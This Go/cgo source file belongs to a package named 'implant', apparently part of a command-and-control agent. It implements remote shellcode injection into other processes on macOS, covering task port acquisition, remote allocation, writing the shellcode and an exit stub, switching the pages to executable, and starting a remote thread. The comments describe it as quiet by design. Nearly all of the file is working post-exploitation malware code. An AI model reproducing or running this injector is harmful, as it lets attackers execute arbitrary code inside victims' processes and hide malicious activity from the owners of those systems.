//go:build darwin
// +build darwin

package implant

// rinject on macOS: task_for_pid → mach_vm_allocate (RW) → write
// shellcode + exit stub → mach_vm_protect (RX) → thread_create_running.
//
// The exit stub is appended so shellcode that returns ends cleanly via
// exit(0) instead of jumping through an uninitialized LR.
//
// Quiet by design: no report on success, errors only.
//
// Requirements on the target (see docs/RINJECT_NOTES.md):
//   - same uid or root for task_for_pid
//   - not a platform/SIP-protected binary
//   - permissive enough code signing to execute injected RX pages
//     (e.g. an ad-hoc signed dev binary with get-task-allow)

/*
#cgo LDFLAGS: -framework Foundation

#include <mach/mach.h>
#include <mach/mach_vm.h>
#include <libproc.h>
#include <string.h>

static kern_return_t rin_task_for_pid(int pid, mach_port_t *task) {
    return task_for_pid(mach_task_self(), pid, task);
}

static kern_return_t rin_remote_alloc(mach_port_t task,
    uint64_t *addr, uint64_t size) {
    return mach_vm_allocate(task, (mach_vm_address_t *)addr,
        (mach_vm_size_t)size, VM_FLAGS_ANYWHERE);
}

static kern_return_t rin_remote_write(mach_port_t task,
    uint64_t addr, const void *data, uint64_t len) {
    return mach_vm_write(task, (mach_vm_address_t)addr,
        (vm_offset_t)data, (mach_msg_type_number_t)len);
}

static kern_return_t rin_remote_protect(mach_port_t task,
    uint64_t addr, uint64_t size, int prot) {
    return mach_vm_protect(task, (mach_vm_address_t)addr,
        (mach_vm_size_t)size, FALSE, (int)prot);
}

#ifdef __arm64__
#include <mach/arm/thread_status.h>
static kern_return_t rin_remote_thread(mach_port_t task,
    uint64_t entry, uint64_t lr, uint64_t sp, thread_t *thread) {
    arm_thread_state64_t state;
    memset(&state, 0, sizeof(state));
    state.__pc = entry;
    state.__lr = lr;
    state.__sp = sp;
    state.__fp = sp;
    return thread_create_running(task, ARM_THREAD_STATE64,
        (thread_state_t)&state, ARM_THREAD_STATE64_COUNT, thread);
}
#else
#include <mach/i386/thread_status.h>
static kern_return_t rin_remote_thread(mach_port_t task,
    uint64_t entry, uint64_t lr, uint64_t sp, thread_t *thread) {
    x86_thread_state64_t state;
    memset(&state, 0, sizeof(state));
    state.__rip = entry;
    state.__rsp = sp;
    (void)lr;
    return thread_create_running(task, x86_THREAD_STATE64,
        (thread_state_t)&state, x86_THREAD_STATE64_COUNT, thread);
}
#endif

static int rin_pid_path(int pid, char *buf, int buflen) {
    return proc_pidpath(pid, buf, (uint32_t)buflen);
}
*/
import "C"

import (
	"fmt"
	"runtime"
	"unsafe"
)

const (
	rinjectDarwinStackPages = 16 // 64 KiB remote stack
	rinjectDarwinPageAlign  = 0x4000
)

// rinjectExitStubDarwin returns exit(0) bytes for the agent's arch.
// Reached only when the injected shellcode returns.
func rinjectExitStubDarwin() []byte {
	if runtime.GOARCH == "arm64" {
		return []byte{
			0x00, 0x00, 0x80, 0xd2, // mov x0, #0
			0x30, 0x00, 0x80, 0xd2, // mov x16, #1 (SYS_exit)
			0x01, 0x00, 0x00, 0xd4, // svc #0
		}
	}
	return []byte{
		0x31, 0xff,                   // xor edi, edi
		0xb8, 0x01, 0x00, 0x00, 0x20, // mov eax, 0x2000001 (SYS_exit)
		0x0f, 0x05,                   // syscall
	}
}

func rinjectInject(pid int, sc []byte) (string, error) {
	// ---- 0. verify target architecture (before touching the target) ----
	var pathBuf [4096]C.char
	targetPath := ""
	if n := C.rin_pid_path(C.int(pid), &pathBuf[0], C.int(len(pathBuf))); n > 0 {
		targetPath = C.GoString(&pathBuf[0])
	}
	if arch := targetArchOfPath(targetPath); arch != "" && arch != runtime.GOARCH {
		return "", fmt.Errorf(
			"rinject: target arch %q does not match agent arch %q; rebuild the shellcode for the target",
			arch, runtime.GOARCH)
	}

	// ---- 1. task port ----
	var task C.mach_port_t
	if kr := C.rin_task_for_pid(C.int(pid), &task); kr != C.KERN_SUCCESS {
		return "", fmt.Errorf(
			"rinject: task_for_pid failed (kr=%d): needs same-uid/root and a non-platform, permissively-signed target",
			kr)
	}

	// ---- 2. shellcode + exit stub in one RW allocation ----
	stub := rinjectExitStubDarwin()
	code := make([]byte, 0, len(sc)+len(stub))
	code = append(code, sc...)
	code = append(code, stub...)
	codeSize := (uint64(len(code)) + rinjectDarwinPageAlign - 1) &^ (rinjectDarwinPageAlign - 1)

	var remoteCode C.uint64_t
	if kr := C.rin_remote_alloc(task, &remoteCode, C.uint64_t(codeSize)); kr != C.KERN_SUCCESS {
		return "", fmt.Errorf("rinject: remote alloc code (kr=%d)", kr)
	}
	stubAddr := uint64(remoteCode) + uint64(len(sc))

	// ---- 3. remote stack ----
	stackSize := uint64(rinjectDarwinStackPages) * 0x1000
	var remoteStack C.uint64_t
	if kr := C.rin_remote_alloc(task, &remoteStack, C.uint64_t(stackSize)); kr != C.KERN_SUCCESS {
		return "", fmt.Errorf("rinject: remote alloc stack (kr=%d)", kr)
	}
	stackTop := uint64(remoteStack) + stackSize - 0x100

	// ---- 4. write, then flip to RX ----
	if kr := C.rin_remote_write(task, remoteCode, unsafe.Pointer(&code[0]), C.uint64_t(len(code))); kr != C.KERN_SUCCESS {
		return "", fmt.Errorf("rinject: remote write (kr=%d)", kr)
	}
	if kr := C.rin_remote_protect(task, remoteCode, C.uint64_t(codeSize), 5); kr != C.KERN_SUCCESS {
		return "", fmt.Errorf("rinject: remote protect RX (kr=%d)", kr)
	}

	// ---- 5. create the remote thread ----
	var thread C.thread_t
	if kr := C.rin_remote_thread(task, remoteCode, C.uint64_t(stubAddr), C.uint64_t(stackTop), &thread); kr != C.KERN_SUCCESS {
		return "", fmt.Errorf("rinject: thread_create_running (kr=%d)", kr)
	}
	return "", nil
}
